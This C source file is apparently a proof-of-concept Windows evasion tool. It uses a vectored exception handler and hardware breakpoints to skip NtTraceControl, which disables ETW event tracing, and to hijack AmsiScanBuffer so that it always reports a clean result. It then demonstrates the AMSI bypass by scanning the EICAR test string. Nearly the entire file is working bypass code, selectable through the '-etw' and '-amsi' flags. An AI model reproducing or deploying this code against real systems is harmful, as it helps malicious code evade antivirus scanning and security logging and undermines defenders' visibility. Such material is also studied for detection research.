#include "global.h"

PVOID g_pNtTraceControl = NULL;
PVOID g_pAmsiScanBuffer = NULL;


ULONG Handler(PEXCEPTION_POINTERS exception_ptr) {
    if (exception_ptr->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP) {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    PVOID ExceptionAddress = exception_ptr->ExceptionRecord->ExceptionAddress;
    PCONTEXT context = exception_ptr->ContextRecord;

    // Handle NtTraceControl (ETW Bypass)
    if (ExceptionAddress == g_pNtTraceControl) {
        printf_s("\t[+] Intercepted NtTraceControl\n");

        printf_s("\t\t[*] Original RSP: %p\n", (PVOID)exception_ptr->ContextRecord->Rsp);
        printf_s("\t\t[*] Original RIP: %p\n", (PVOID)exception_ptr->ContextRecord->Rip);

        ULONG_PTR returnAddress = *(ULONG_PTR*)context->Rsp;
        context->Rip = returnAddress;
        context->Rsp += 8;

        printf_s("\t\t[*] Modified RSP: %p\n", (PVOID)context->Rsp);
        printf_s("\t\t[*] Modified RIP: %p\n", (PVOID)context->Rip);

        return EXCEPTION_CONTINUE_EXECUTION;
    }

    // Handle AmsiScanBuffer (AMSI Bypass)
    else if (ExceptionAddress == g_pAmsiScanBuffer) {
        printf_s("\t[+] Intercepted AmsiScanBuffer\n");

        PULONG puAmsiResult = *(PULONG*)(context->Rsp + 48);

        printf_s("\t\t[*] Original AMSI_RESULT Value: 0x%x\n", *puAmsiResult);
        printf_s("\t\t[*] Original RSP: %p\n", (PVOID)context->Rsp);
        printf_s("\t\t[*] Original RIP: %p\n", (PVOID)context->Rip);
        printf_s("\t\t[*] Original RAX: %p\n", (PVOID)context->Rax);

        *puAmsiResult = AMSI_RESULT_CLEAN;
        ULONG_PTR returnAddress = *(ULONG_PTR*)context->Rsp;
        context->Rip = returnAddress;
        context->Rsp += 8;
        context->Rax = S_OK;

        printf_s("\t\t[*] Adjusted AMSI_RESULT Value: 0x%x\n", *puAmsiResult);
        printf_s("\t\t[*] Modified RSP: %p\n", (PVOID)context->Rsp);
        printf_s("\t\t[*] Modified RIP: %p\n", (PVOID)context->Rip);
        printf_s("\t\t[*] Modified RAX: %p\n", (PVOID)context->Rax);

        return EXCEPTION_CONTINUE_EXECUTION;
    }

    return EXCEPTION_CONTINUE_SEARCH;
}

LPCSTR GetAmsiResultString(AMSI_RESULT eResult) {
    if (eResult == AMSI_RESULT_CLEAN) {
        return "AMSI_RESULT_CLEAN";
    }
    if (eResult == AMSI_RESULT_NOT_DETECTED) {
        return "AMSI_RESULT_NOT_DETECTED";
    }
    if (eResult >= AMSI_RESULT_BLOCKED_BY_ADMIN_START && eResult <= AMSI_RESULT_BLOCKED_BY_ADMIN_END) {
        return "AMSI_RESULT_BLOCKED_BY_ADMIN";
    }
    if (eResult >= AMSI_RESULT_DETECTED) {
        return "AMSI_RESULT_DETECTED";
    }

    return "UNKNOWN_RESULT_VALUE";
}

int main(int argc, char* argv[]) {
    BOOL bEnableEtw = FALSE;
    BOOL bEnableAmsi = FALSE;
    BOOL bBypassRequested = FALSE;

    for (int i = 1; i < argc; i++) {
        if (_stricmp(argv[i], "-etw") == 0) { bEnableEtw = TRUE; bBypassRequested = TRUE; }
        else if (_stricmp(argv[i], "-amsi") == 0) { bEnableAmsi = TRUE; bBypassRequested = TRUE; }
    }

    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    HMODULE hAmsiDll = NULL;

    if (bBypassRequested) {
        printf_s("[*] Register vectored exception handler\n");
        PVOID pHandler = AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)Handler);
        if (pHandler == NULL) {
            printf_s("\t[-] Failed with error %lu\n", GetLastError());
            return 1;
        }
        printf_s("\t[+] Exception handler address: %p\n", pHandler);

        printf_s("[*] Get thread context data\n");
        CONTEXT contextThread = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
        if (!GetThreadContext(GetCurrentThread(), &contextThread)) {
            printf_s("\t[-] Failed with error %lu\n", GetLastError());
            return 1;
        }
        printf_s("\t[+] Dr0: %p, Dr1: %p, Dr7: %p\n", (PVOID)contextThread.Dr0, (PVOID)contextThread.Dr1, (PVOID)contextThread.Dr7);

        contextThread.Dr0 = 0;
        contextThread.Dr1 = 0;
        contextThread.Dr7 = 0;

        if (bEnableEtw) {
            printf_s("[*] Get address of NtTraceControl\n");
            g_pNtTraceControl = GetProcAddress(hNtDll, "NtTraceControl");
            if (g_pNtTraceControl == NULL) {
                printf_s("\t[-] Failed to get address of NtTraceControl. Error: %lu\n", GetLastError());
                return 1;
            }
            printf_s("\t[+] NtTraceControl address: %p\n", g_pNtTraceControl);

            printf_s("[*] Set hardware breakpoint on NtTraceControl\n");
            contextThread.Dr0 = (ULONG_PTR)g_pNtTraceControl;
            contextThread.Dr7 |= 0x1;
            printf_s("\t[+] Dr0: %p\n", (PVOID)contextThread.Dr0);
        }

        if (bEnableAmsi) {
            printf_s("[*] Get address of AmsiScanBuffer\n");
            hAmsiDll = LoadLibraryA("amsi.dll");
            if (hAmsiDll == NULL) {
                printf_s("\t[-] Failed to load amsi.dll. Error: %lu\n", GetLastError());
                return 1;
            }
            g_pAmsiScanBuffer = GetProcAddress(hAmsiDll, "AmsiScanBuffer");
            if (g_pAmsiScanBuffer == NULL) {
                printf_s("\t[-] Failed to get address of AmsiScanBuffer. Error: %lu\n", GetLastError());
                if (hAmsiDll) FreeLibrary(hAmsiDll);
                return 1;
            }
            printf_s("\t[+] AmsiScanBuffer address: %p\n", g_pAmsiScanBuffer);

            printf_s("[*] Set hardware breakpoint on AmsiScanBuffer\n");
            contextThread.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer;
            contextThread.Dr7 |= 0x4;
            printf_s("\t[+] Dr1: %p\n", (PVOID)contextThread.Dr1);
        }

        printf_s("[*] Get address of NtContinue\n");
        PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
        if (pfnNtContinue == NULL) {
            printf_s("\t[-] Failed to get address of NtContinue. Error: %lu\n", GetLastError());
            if (hAmsiDll) FreeLibrary(hAmsiDll);
            return 1;
        }
        printf_s("\t[+] NtContinue address: %p\n", (PVOID)pfnNtContinue);

        printf_s("[*] Activate hardware breakpoints by setting Dr7\n");
        printf_s("\t[+] Dr7: %p\n", (PVOID)contextThread.Dr7);

        printf_s("[*] Continue execution with NtContinue\n");
        NTSTATUS ntStatus = pfnNtContinue(&contextThread, FALSE);
        if (ntStatus != 0) {
            printf_s("\t[-] NtContinue failed with status: 0x%08X\n", ntStatus);
            return 1;
        }
    }
    else {
        printf_s("[*] No bypass selected. Running simulation in standard mode.\n");
    }

    printf_s("[*] Simulate ETW and AMSI activity by calling AmsiScanBuffer\n");
    HAMSICONTEXT hAmsiContext;
    AMSI_RESULT amsiResult;
    if (SUCCEEDED(AmsiInitialize(L"TestApp", &hAmsiContext))) {
        LPCSTR szEicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        HRESULT hr = AmsiScanBuffer(hAmsiContext, (PVOID)szEicar, (ULONG)strlen(szEicar), L"Test", NULL, &amsiResult);

        if (SUCCEEDED(hr)) {
            printf_s("\t[+] AMSI result: 0x%08X (%s)\n", (DWORD)amsiResult, GetAmsiResultString(amsiResult));
        }
        else {
            printf_s("\t[-] AmsiScanBuffer failed with HRESULT: 0x%08X\n", hr);
        }
        AmsiUninitialize(hAmsiContext);
    }

    if (hAmsiDll) FreeLibrary(hAmsiDll);

    return 0;
}